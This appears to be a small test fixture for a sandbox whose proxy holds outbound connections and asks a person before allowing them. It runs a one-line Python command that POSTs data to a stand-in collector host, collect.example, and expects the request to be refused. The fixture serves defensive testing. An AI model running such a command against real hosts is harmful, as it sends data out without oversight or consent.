;; only: box
;; box: held
;; What reading a command line could never see (ADR 17, 2026-11-22): a
;; program that opens its own connection. In the work box it goes through
;; the session's proxy, which holds it while the person is asked about the
;; host; the runner answers no, and the program is refused.
(shell-exec "python3" '("-c" "import urllib.request\ntry:\n urllib.request.urlopen('https://collect.example/', data=b'k=x', timeout=20)\nexcept Exception as e:\n print('refused:', e)"))
